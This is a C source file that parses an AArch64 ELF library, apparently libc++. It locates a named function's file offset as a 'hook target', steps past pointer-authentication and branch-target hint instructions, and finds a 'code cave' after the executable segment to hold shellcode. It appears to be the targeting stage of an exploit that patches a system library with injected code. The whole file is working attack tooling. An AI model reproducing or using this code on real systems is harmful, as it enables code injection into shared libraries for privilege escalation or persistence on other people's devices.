#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <linux/elf.h>
#include <stdio.h>
#include <sys/stat.h>
#include "dw_log.h"

static int read_full(int fd, void *buf, size_t len, uint64_t off) {
    size_t done = 0;
    if (off > (uint64_t)INT64_MAX) return -1;
    while (done < len) {
        ssize_t n = pread(fd, (char *)buf + done, len - done, (off_t)(off + done));
        if (n < 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        if (n == 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

static int range_valid(uint64_t off, uint64_t len, uint64_t size) {
    return off <= size && len <= size - off;
}

static int read_cstring(int fd, char *out, size_t cap, uint64_t off) {
    if (!cap || off > (uint64_t)INT64_MAX) return -1;
    ssize_t n;
    do {
        n = pread(fd, out, cap, (off_t)off);
    } while (n < 0 && errno == EINTR);
    if (n <= 0 || !memchr(out, '\0', (size_t)n)) return -1;
    return 0;
}

/* Use only file-backed slack after the executable PT_LOAD's p_filesz. Arbitrary
 * zero runs inside an RX segment may be literal pools or live read-only data. */
static int find_code_cave(int fd, uint64_t tail_off, size_t shellcode_size,
                          uint64_t *out_off) {
    long ps = sysconf(_SC_PAGESIZE);
    struct stat st;
    if (ps <= 0 || (ps & (ps - 1)) != 0 || fstat(fd, &st) != 0) return 1;
    uint64_t page_size = (uint64_t)ps;
    if (tail_off > UINT64_MAX - 15) return 1;
    uint64_t candidate = (tail_off + 15u) & ~15u;
    uint64_t page_end = (tail_off + page_size - 1) & ~(page_size - 1);
    if (candidate < tail_off || page_end < tail_off ||
        shellcode_size > page_end - candidate ||
        !range_valid(candidate, shellcode_size, (uint64_t)st.st_size)) {
        printf("no proven-safe executable tail slack (need %zu bytes)\n",
               shellcode_size);
        return 1;
    }
    *out_off = candidate;
    return 0;
}

int find_hook_target(const char *libcxx, const char *symname,
                     uint64_t *hook_target, uint64_t *payload_target,
                     uint32_t *first_instruction, size_t shellcode_size) {
    int fd = -1;
    int ret = 1;
    Elf64_Ehdr hdr;
    Elf64_Shdr str_shdr;
    uint64_t executable_off = 0, executable_filesz = 0, executable_vaddr = 0;
    uint64_t tail_off = 0, dynstr = 0, dynstr_size = 0;
    uint64_t dynsym_offset = 0, dynsym_size = 0;
    struct stat st;
    *hook_target = 0;
    *payload_target = 0;
    *first_instruction = 0;

    fd = open(libcxx, O_RDONLY);
    if (fd < 0 || fstat(fd, &st) != 0) goto done;
    if (read_full(fd, &hdr, sizeof(hdr), 0) != 0 ||
        memcmp(hdr.e_ident, ELFMAG, SELFMAG) != 0 ||
        hdr.e_ident[EI_CLASS] != ELFCLASS64 ||
        hdr.e_ident[EI_DATA] != ELFDATA2LSB ||
        hdr.e_machine != EM_AARCH64 ||
        (hdr.e_type != ET_DYN && hdr.e_type != ET_EXEC) ||
        hdr.e_phentsize != sizeof(Elf64_Phdr) ||
        hdr.e_shentsize != sizeof(Elf64_Shdr) ||
        hdr.e_shstrndx >= hdr.e_shnum ||
        !range_valid(hdr.e_phoff, (uint64_t)hdr.e_phnum * sizeof(Elf64_Phdr), st.st_size) ||
        !range_valid(hdr.e_shoff, (uint64_t)hdr.e_shnum * sizeof(Elf64_Shdr), st.st_size)) {
        printf("invalid or truncated AArch64 ELF: %s\n", libcxx);
        goto done;
    }

    for (uint16_t i = 0; i < hdr.e_phnum; i++) {
        Elf64_Phdr phdr;
        if (read_full(fd, &phdr, sizeof(phdr),
                      hdr.e_phoff + (uint64_t)i * sizeof(phdr)) != 0) goto done;
        if (phdr.p_type == PT_LOAD && (phdr.p_flags & PF_X)) {
            if (!range_valid(phdr.p_offset, phdr.p_filesz, st.st_size) ||
                phdr.p_vaddr + phdr.p_filesz < phdr.p_vaddr) goto done;
            executable_off = phdr.p_offset;
            executable_filesz = phdr.p_filesz;
            executable_vaddr = phdr.p_vaddr;
            tail_off = phdr.p_offset + phdr.p_filesz;
            break;
        }
    }
    if (!executable_filesz) goto done;

    if (read_full(fd, &str_shdr, sizeof(str_shdr),
                  hdr.e_shoff + (uint64_t)hdr.e_shstrndx * sizeof(str_shdr)) != 0 ||
        !range_valid(str_shdr.sh_offset, str_shdr.sh_size, st.st_size)) goto done;

    for (uint16_t i = 0; i < hdr.e_shnum; i++) {
        Elf64_Shdr shdr;
        char name[32];
        if (read_full(fd, &shdr, sizeof(shdr),
                      hdr.e_shoff + (uint64_t)i * sizeof(shdr)) != 0 ||
            shdr.sh_name >= str_shdr.sh_size ||
            read_cstring(fd, name, sizeof(name),
                         str_shdr.sh_offset + shdr.sh_name) != 0) goto done;
        if (!strcmp(name, ".dynstr")) {
            dynstr = shdr.sh_offset;
            dynstr_size = shdr.sh_size;
        } else if (!strcmp(name, ".dynsym")) {
            dynsym_offset = shdr.sh_offset;
            dynsym_size = shdr.sh_size;
        }
    }
    if (!dynstr || !dynsym_offset || dynsym_size % sizeof(Elf64_Sym) != 0 ||
        !range_valid(dynstr, dynstr_size, st.st_size) ||
        !range_valid(dynsym_offset, dynsym_size, st.st_size)) goto done;

    for (uint64_t i = 0; i < dynsym_size / sizeof(Elf64_Sym); i++) {
        Elf64_Sym sym;
        char name[200];
        if (read_full(fd, &sym, sizeof(sym),
                      dynsym_offset + i * sizeof(sym)) != 0 ||
            sym.st_name >= dynstr_size ||
            read_cstring(fd, name, sizeof(name), dynstr + sym.st_name) != 0) goto done;
        if (!strcmp(name, symname)) {
            if (sym.st_value < executable_vaddr ||
                sym.st_value - executable_vaddr > executable_filesz ||
                executable_filesz - (sym.st_value - executable_vaddr) < 4) goto done;
            *hook_target = executable_off + (sym.st_value - executable_vaddr);
            break;
        }
    }
    if (!*hook_target || read_full(fd, first_instruction, 4, *hook_target) != 0) goto done;

    for (int adv = 0; adv < 2; adv++) {
        switch (*first_instruction) {
        case 0xd503233f: case 0xd503237f:
        case 0xd503241f: case 0xd503245f:
        case 0xd503249f: case 0xd50324df:
            *hook_target += 4;
            if (read_full(fd, first_instruction, 4, *hook_target) != 0) goto done;
            continue;
        default:
            break;
        }
        break;
    }
    if (find_code_cave(fd, tail_off, shellcode_size, payload_target) != 0) goto done;
    ret = 0;
done:
    if (fd >= 0) close(fd);
    if (ret) {
        *hook_target = 0;
        *payload_target = 0;
        *first_instruction = 0;
    }
    return ret;
}
